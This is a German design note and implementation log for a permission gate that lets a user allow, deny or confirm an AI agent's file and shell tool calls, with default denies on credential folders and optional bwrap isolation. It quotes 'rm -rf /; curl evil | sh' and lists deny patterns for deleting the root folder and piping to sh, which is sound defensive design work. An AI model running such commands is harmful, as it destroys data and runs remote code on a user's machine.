# Foot Sandbox — Permission-Gate für `file_*` / `exec_*`

> Status: **UMGESETZT.** Alle fünf Milestones (M1–M5) erledigt; Foot-Suite
> 240 grün. Produktive Spec: `specification/public/foot-sandbox.md`.
> Dieses Dokument bleibt als Design-Notiz / Implementierungs-Log.
>
> Ziel: Brain-getriebene File- und Exec-Tool-Calls auf dem Foot-Host
> laufen nicht mehr ungeprüft. Ein Permission-Gate entscheidet pro
> Call **allow / deny / ask**; bei „ask" fragt das REPL den User in
> einem Menü und kann die Entscheidung persistent merken.

## 1. Motivation

`ClientToolService.dispatch()` ruft heute für jeden eingehenden
`client-tool-invoke` zentral `ClientSecurityService.permit(toolName,
params)` — der Hook gibt aktuell **immer `true`** zurück
(`ClientSecurityService.java:31`, explizit als v1-Erweiterungspunkt
dokumentiert). Damit darf das Brain jeden Pfad lesen/schreiben und jeden
Shell-Befehl auf der User-Maschine starten. Die Sandbox füllt genau
diesen Seam — **kein Umbau der einzelnen Tools nötig**.

**Wichtige Ehrlichkeit:** Command-Matching auf einem Shell-String
(`rm -rf /; curl evil | sh`, `$(...)`, Pipes, env-Expansion) ist
prinzipiell schwach. Das ist **Schutz vor Versehen + user-in-the-loop-
Bestätigung, keine echte Sicherheitsgrenze**. Eine harte Sandbox bräuchte
OS-Level (macOS seatbelt / Linux landlock / Container) — explizit
**nicht** Teil dieses Plans.

## 2. Entscheidungen (festgenagelt)

| Frage | Entscheidung |
|---|---|
| Default-Modus | Sandbox **an**. `--no-sandbox` (bzw. `vance.permissions.sandbox=false`) hebt alles auf (= „ohne Sandbox", alle Pfade + Befehle frei). |
| No-Match + kein Mensch erreichbar (non-TTY / daemon-Profil / `--no-tools` / Frage-Timeout) | **deny** (sicherer Fallback). |
| Matching | **Glob** für Pfade (reuse `tools/file/GlobMatchers`), **Regex** für Commands. |
| deny-Match | **Harte Ablehnung, kein Menü.** (Sonst wäre „verbieten immer" sinnlos.) |
| v1-Scope | Nur `client_file_*` + `client_exec_run`. JS-Tool (`client_javascript`) und Pack-Tools (REST/MCP) bleiben außen vor — eigene Vertrauensgrenze, später. |

## 3. Auswertungs-Logik

Pro eingehendem Tool-Call in `ClientSecurityService`:

1. Sandbox aus → `ALLOW`.
2. Tool nicht in Sandbox-Scope (kein `file_*`/`exec_*`) → `ALLOW`
   (v1: JS + Pack ungated).
3. Tool → Domäne + Subjekt extrahieren:
   - `client_file_*` → Domäne **paths**, Subjekt = `params.path`
     (einheitlich; grep/find tragen zusätzlich `pattern`, aber der
     Pfad-Scope ist `path`).
   - `client_exec_run` → Domäne **commands**, Subjekt = `params.command`.
4. **Pfad kanonisieren** *bevor* gematcht wird: `~`/`~/…` expandieren
   (`ClientFilePaths` kann das schon), dann `..`, Symlinks → absoluter
   Realpath. Sonst umgeht `~/foo/../secret` jede `deny: ~/.ssh/**`-Regel
   trivial. Match läuft gegen den Realpath **und** würde idealerweise
   auch den Original-String prüfen (Realpath kann bei nicht-existenten
   Zielen scheitern — dann Fallback auf absolut-normalisiert ohne
   Symlink-Auflösung).
5. **deny** matcht → `DENY` (hart, kein Menü).
6. **allow** matcht → `ALLOW`.
7. keins matcht → `ASK`.

`ASK` → Menü (siehe §5). Ergebnis: `ALLOW`/`DENY`, optional persistiert.

## 4. Config-Ablage

**Entscheidung:** Es gibt eine **zentrale** Quelle und eine **optionale,
nur verschärfende** projekt-lokale Quelle:

- **Zentral** `~/.vance/permissions.yaml` — die volle Policy des Users
  (allow + deny + `sandbox`-Switch). Das ist die einzige Datei, die der
  „always"-Mechanismus schreibt.
- **Lokal** `./.vance/permissions.yaml` (CWD) — **nur Verschärfung**.
  Ein Projekt darf die Policy strenger, **nie** weiter machen.

### 4.1 Tightening-only Merge (`effectiveConfig`)

Der Merge ist **asymmetrisch** — die lokale Datei kann nur strenger machen:

| Aspekt | Verhalten |
|---|---|
| `paths.deny` / `commands.deny` (lokal) | werden an die zentralen Denies **angehängt** |
| `paths.allow` / `commands.allow` (lokal) | **ignoriert** (würde weiten) |
| `sandbox: true` (lokal) | **erzwingt Sandbox an**, auch wenn zentral `false` |
| `sandbox: false` (lokal) | **ignoriert** (kann nicht abschwächen) |

`sandbox` ist nullable (`Boolean`) — eine **fehlende** lokale Datei
(POJO-Default) darf die Sandbox nicht versehentlich erzwingen. Resolve:
`zentral != false` → an; lokales `true` zieht zusätzlich auf an.

### 4.2 Loader

Dedizierter `PermissionConfigLoader` (Option B), bewusst **außerhalb** des
Spring-Property-Trees:

- Liest zentral + lokal, baut über `effectiveConfig()` die gemergte Policy.
  Pfade der Dateien per `vance.permissions.file` /
  `vance.permissions.local-file` überschreibbar (v.a. Tests).
- Glob (eigener `PermissionPaths.globMatcher`, gegen kanonischen
  Realpath), Regex via `java.util.regex` (compile fail-fast mit klarer
  Meldung bei kaputtem Pattern).
- Hot-reload v2; v1 lädt beim Boot + nach jedem „always"-Write neu.
- **Default-Denies (bestätigt für v1):** gebündelter, nicht
  überschreibbarer Deny-Floor als Code-Konstante (`~/.ssh/**`,
  `~/.aws/**`, `~/.gnupg/**`, `~/.vance/**`), immer ausgewertet
  zusätzlich zu den Datei-Denies — der Sicherheits-Boden. (`~/.config/**`
  bewusst **nicht** drin: zu breit.)

### 4.3 „always"-Persistenz-Ziel

- „once" (allow/deny einmal) → nur **In-Memory** für die laufende
  Session, kein File-Write.
- „always" → **immer** nach der **zentralen** `~/.vance/permissions.yaml`
  geschrieben. Die lokale Datei ist hier **read-only** (Projekt-Tightening,
  vom User-Workflow nicht beschrieben). Datei wird angelegt falls nötig;
  bestehende Regeln bleiben erhalten, neue Regel wird angehängt (idempotent).

### 4.4 Config-Schema

```yaml
# ~/.vance/permissions.yaml  (zentral — volle Policy)
permissions:
  sandbox: true
  paths:
    deny:  ["/etc/**"]                               # Floor (~/.ssh etc.) ist implizit
    allow: ["~/projects/**", "./**"]
  commands:
    deny:  ["^\\s*rm\\s+-rf\\s+/", "\\|\\s*sh\\b"]    # Regex auf command-String
    allow: ["^git( |$)", "^ls( |$)", "^cat ", "^sed -n"]

# ./.vance/permissions.yaml  (lokal — nur Verschärfung; allow/sandbox:false ignoriert)
permissions:
  sandbox: true                  # darf nur an-zwingen
  paths:
    deny: ["./dist/**"]          # zusätzliche Denies
  commands:
    deny: ["^git push"]
```
(`sandbox: false` zentral ≙ `--no-sandbox`. CLI-Flag schlägt Datei.)

## 5. Interaktive Rückfrage (der Knackpunkt)

`dispatch()` läuft auf dem **WS-Handler-Thread** und muss dem Brain
**synchron** antworten; das Brain hat ~30 s Tool-Timeout. Gleichzeitig
kann das REPL gerade eine Chat-Antwort streamen oder per `readLine` auf
Eingabe warten (`PromptGate` trackt, ob das Terminal exklusiv dem REPL
gehört).

**Menü (4 Optionen, wie spezifiziert):**
- erlauben (einmal) → `ALLOW`, nichts persistiert
- erlauben (immer) → `ALLOW` + Regel in allow-Store
- verbieten (einmal) → `DENY`, nichts persistiert
- verbieten (immer) → `DENY` + Regel in deny-Store

**Koordination:**
- Eine `PermissionPrompt`-Komponente koordiniert mit `PromptGate` +
  REPL: Menü wird über `LineReader.printAbove` / einen modalen
  Prompt eingeblendet, der laufende Chat-Stream wird kurz pausiert.
- **Frage-Timeout (bestätigt für v1):** Menü selbst hat einen Timeout
  (25 s, knapp unter dem Brain-Tool-Timeout). Läuft er ab → `DENY`
  (= No-Match-Fallback). Kein „pending"-Heartbeat ans Brain in v1.
  *(Alternative: Foot heartbeatet dem Brain „pending" und hält länger —
  v2; v1 nimmt den simplen Timeout-Deny.)*
- **Kein Mensch erreichbar** (`!PromptGate`-fähig / non-TTY /
  daemon-Profil / `--no-tools`) → sofort `DENY`, kein Menü.
- Parallele Calls: nur **ein** Menü gleichzeitig (Mutex); weitere
  `ASK`-Calls warten oder werden gequeued, damit das Terminal nicht
  von mehreren Prompts zerrissen wird.

**„always" → Regel ableiten (exakter Match):**
Aus dem konkreten Subjekt eine **exakte** Regel bauen:
- Pfad: das konkrete kanonisierte Subjekt als Glob ohne Wildcards
  (matcht genau diesen Pfad).
- Command: `^<Regex.quote(command)>$` (matcht genau diesen String).

Kein Vorschlags-Glob/-Regex und keine Editier-Möglichkeit im Menü in v1 —
breitere Regeln schreibt der User von Hand in `~/.vance/permissions.yaml`.

## 6. Implementierungs-Milestones

1. **Config + Loader.** ✅ **erledigt** (Package `de.mhus.vance.foot.permission`)
   - `PermissionConfig`-POJO (nullable `Boolean sandbox`), `PermissionDecision`,
     `PermissionDomain`, `PermissionPaths` (canonicalize + globMatcher),
     `PermissionPolicy` (compile + evaluatePath/evaluateCommand),
     `PermissionConfigLoader` (zentral + lokal, `effectiveConfig` Tightening-Merge,
     `loadPolicy`, `appendRule`), `PermissionConfigException`.
   - 25 Unit-Tests grün: deny-vor-allow, Glob-/Regex-Match, Realpath-Kanonisierung
     inkl. `..`-Umgehungsversuch, Floor-Deny (auch gegen `allow ~/**`),
     Tightening-Merge (lokale Deny angehängt, lokale Allow ignoriert, lokales
     `sandbox:true` erzwingt, `sandbox:false` ignoriert, absente Datei neutral),
     Round-Trip-Write + Idempotenz, kaputtes File/Regex → Exception.
2. **Gate-Logik in `ClientSecurityService`.** ✅ **erledigt**
   - `evaluate(tool, params)` → `PermissionDecision`; Scope-Erkennung
     (`client_exec_run`→COMMAND, `client_file_*`→PATH, sonst NONE→ALLOW),
     Subjekt-Extraktor (`path`, default `.` wenn leer; `command`).
   - Sandbox-aus / out-of-scope → ALLOW; leerer Command → DENY.
   - `permit` bleibt boolean (dispatch unverändert): ALLOW→true, sonst
     false. ASK → headless-Fallback DENY, bis das REPL-Menü (M4) greift.
   - `denyReason` nennt Pfad/Command + ob deny-Regel oder kein-allow.
   - 10 Unit-Tests grün (alle Verdict-Pfade, out-of-scope, Floor-Deny
     durch File-Tool, denyReason); volle Foot-Suite 230 grün.
3. **CLI-Flag + Entscheidungs-Persistenz.** ✅ **erledigt**
   - ✅ `PermissionService` (Sandbox-Status + Policy, `reload`).
   - ✅ `--no-sandbox` (Picocli-Option) → `PermissionService.disableSandbox()`.
     **CLI schlägt Datei**: das Flag überstimmt auch ein lokales
     `sandbox: true` — der Operator darf auf seiner Maschine eskapieren;
     ein Projekt-File kann das nicht verhindern.
   - ✅ Startup-Warnung: ist die Sandbox beim Start aus, gibt
     `VanceFootCommand` eine **rote 3-zeilige Rahmen-Box** aus
     (`ChatTerminal.printBoxed` / `buildBox`, getestet).
   - **Kein separater In-Memory-Store nötig** (Designänderung ggü. Plan):
     „einmal" gilt nur für den einen Call (kein State), „immer" persistiert
     in die zentrale Datei + `PermissionService.reload()` — die Datei *ist*
     der Store. Spätere identische Calls matchen direkt die Regel.
4. **Interaktive Rückfrage.** ✅ **erledigt**
   - `PendingPermissionPrompt` (Cross-Thread-Handoff WS↔REPL via
     `ArrayBlockingQueue(1)`, `ReentrantLock` als Single-Prompt-Mutex,
     25 s Timeout→deny), `PermissionPrompt` (Menü via `printBoxed`,
     headless→deny, „always"→`appendRule`+`reload`).
   - **Antwort-Abfang** in `ChatInputService` (`offerAnswer`) **auf dem
     REPL-Thread, vor dem Async-Executor** — sonst Deadlock (der Async-
     Thread hängt im Chat-Roundtrip, dessen Tool-Call auf die Antwort wartet).
   - Gate: `ClientSecurityService` hängt an `InteractivePermissionResolver`
     (Interface, von `PermissionPrompt` implementiert) — entkoppelt das
     tools-Package vom UI und ist stubbar.
   - 4-Options-Menü: `[1] allow once [2] allow always [3] deny once [4] deny always`.
   - 18 Unit-Tests grün (Pending-Handoff inkl. Timeout/Invalid/Blank,
     Prompt-Persistenz/Headless, Gate-ASK-Pfade); volle Foot-Suite **240 grün**.
   - **Bekannte v1-Grenze:** der Prompt blockiert den WS-Empfangs-Callback
     (bis 25 s) — konsistent mit dem bestehenden Verhalten (exec blockiert
     ihn heute schon bis 15 s). Bei langsamer Antwort *und* langsamem Tool
     kann das Brain-Tool-Timeout (~30 s) überschritten werden; das Tool
     läuft lokal trotzdem. Kein „pending"-Heartbeat in v1.
5. **Spec schreiben.** ✅ **erledigt** — `specification/public/foot-sandbox.md`.
6. **Exec-Isolation (opt-in).** ✅ **erledigt** — Design siehe §8.
   - `PermissionConfig.Exec/Isolation` (nullable `exec`), `ExecIsolation`
     (pures Value-Objekt mit `wrap()`), `effectiveConfig`-Merge (zentral
     gewinnt, lokal führt nur ein), `PermissionService.isolation()`
     (aktiv nur bei Sandbox-an + `mode: custom` + valider `{cmd}`-Wrapper),
     `ClientExecutorService.buildArgv` wrappt statt `/bin/sh -c`.
   - 12 Unit-Tests grün (ExecIsolation-wrap, Service-Auflösung, Loader-Merge);
     volle Foot-Suite **252 grün**. Spec §11.

## 7. Status — alle Punkte geklärt

- Permissions zentral in `~/.vance/permissions.yaml` (Option B, volle
  Policy) **plus** optionales lokales `./.vance/permissions.yaml`, das die
  Policy **nur verschärfen** darf (zusätzliche Denies + `sandbox: true`;
  allow/`sandbox: false` ignoriert).
- „always" schreibt **immer** in die zentrale Datei; „always"-Regel ist
  **exakter Match**.
- **Default-Deny-Floor** wird in v1 mitgeliefert (nicht überschreibbar).
- **Frage-Timeout** 25 s → Deny; kein Brain-Heartbeat in v1.
- **Spec** (`specification/public/foot-sandbox.md`) wird **am Ende der
  Implementierung** geschrieben (Milestone 5), nicht vorab.

## 8. Exec-Isolation (opt-in) — geplant

**Motivation.** Das Command-Gate (§3, Domäne `commands`) ist Regex auf dem
rohen Shell-String — best-effort, umgehbar durch Quoting, `$HOME`,
Subshells, Verkettung. Wer ein Command zwar *laufen lassen*, aber dessen
**Dateisystem-Zugriff** hart begrenzen will (z.B. „nur im Projektordner,
kein `/etc`, kein `~/.ssh`, kein `../`"), braucht **OS-Isolation**, nicht
mehr Regex. Heute startet `ClientExecutorService` schlicht
`new ProcessBuilder("/bin/sh", "-c", command)` — keinerlei Confinement.

**Prinzip.** Isolation und Gate sind **orthogonal**: erst Allow/Deny/Ask
(darf das Command überhaupt laufen?), dann läuft das erlaubte Command in
einem **Wrapper**, der FS/Netz einsperrt. Beides kombinierbar.

**v1-Design — template-basiert, opt-in.** Keine Plattform-Magie, keine
hartcodierten Tool-Annahmen; Foot injiziert nur in ein vom User
definiertes Wrapper-Template. Config in der zentralen `permissions.yaml`:

```yaml
permissions:
  exec:
    isolation:
      mode: custom            # none (default) | custom
      workdir: "./"           # einziger beschreibbarer Pfad ({workdir})
      # {cmd} = Original-Command (sh-escaped), {workdir} = aufgelöster Pfad
      wrapper: "bwrap --ro-bind /usr /usr --ro-bind /bin /bin --ro-bind /lib /lib
                --bind {workdir} {workdir} --chdir {workdir} --unshare-net
                /bin/sh -c {cmd}"
```

- `mode: none` (Default) → unverändertes Verhalten.
- `mode: custom` → `ClientExecutorService` baut die argv aus dem Template
  (Platzhalter `{cmd}`/`{workdir}` ersetzt; **keine** Shell-Re-Interpolation
  des Templates selbst → argv-Liste, kein `sh -c` aufs Template).
- Local-Tightening: ein lokales `./.vance/permissions.yaml` darf Isolation
  **einschalten/verschärfen**, nie abschalten (analog §4.2).

**v2 (später).** Bequeme Presets `mode: bwrap | docker | sandbox-exec`,
die das Template plattformgerecht vorbelegen; Platform-Detection + klare
Fehlermeldung wenn das Wrapper-Binary fehlt.

**Caveats.** Isolation bricht bewusst Commands, die Host-Pfade/Env/Netz
brauchen — das ist der Sinn, aber Reibung. Env-Expansion/Subshells löst
erst der Kernel/Container, nicht das Gate. Bestehende Alternative für
„Scratch-confined exec": WorkTarget **WORK** (server-seitig, anderes
Trust-Modell — siehe `specification/public/work-target.md`).

**Tests (geplant).** argv-Bau aus Template (Platzhalter-Substitution,
`{cmd}`-Escaping), `mode: none` unverändert, Local darf nur verschärfen.

## 9. Brain-side WORK-Confinement — ✅ erledigt

Pendant zur Foot-Sandbox für die brain-seitigen WORK-Tools (`work_file_*` /
`work_exec_run`), aber **headless → keine Rückfrage**. Regel: alles außerhalb
des Workspace-Folders (RootDir) ist verboten. Produktive Spec:
`specification/public/work-target.md` §8.

- **`WorkspaceRootService`** (vance-shared) — zentraler Containment-Gate.
  `resolveWithin(base, path)`: blank/NUL-Check, `normalize()`+`startsWith`
  (syntaktisch), plus **Symlink-Härtung** (`toRealPath` des tiefsten
  existierenden Vorfahren muss in der realen Base liegen; hängende Symlinks
  → abgelehnt). `WorkspaceService.resolve()` delegiert dorthin (Inline-Check
  entfernt). Schließt die zuvor offene Symlink-Escape-Lücke.
- **Exec-Isolation** (`work_exec_run`): `vance.exec.isolation.{mode,wrapper}`
  (default `none`), `{workdir}`=RootDir-cwd des Jobs / `{cmd}`; `ExecManager.buildArgv`
  wrappt die argv via pures `ExecIsolation` (brain-seitig, eigenes Helper —
  Foot-Code ist nicht referenzierbar). Mechanik identisch zu §8.
- Tests: `WorkspaceRootServiceTest` (9 — Escape/Symlink/dangling/inside-ok),
  `ExecIsolationTest` (6, brain). vance-shared **678 grün**, brain
  WorkTarget/Exec/Workspace **260 grün**.
- **Scope-Hinweis:** Exec-Pfad-Confinement geht nur per OS-Isolation (Wrapper),
  nicht per Pfad-Check — wie beim Foot. Ohne aktivierte Isolation kann ein
  `work_exec_run`-Shell-Befehl weiterhin beliebige Pfade lesen.
- **Config & Deployment:** `vance.exec.isolation` in `application.yml`
  (Default-Wrapper bwrap, `mode` env-überschreibbar via
  `VANCE_EXEC_ISOLATION_MODE`, Default `none`). Brain-Dockerfile installiert
  `bubblewrap`, damit Isolation im Container nur noch eingeschaltet werden
  muss (Runtime muss unprivilegierte User-Namespaces erlauben).
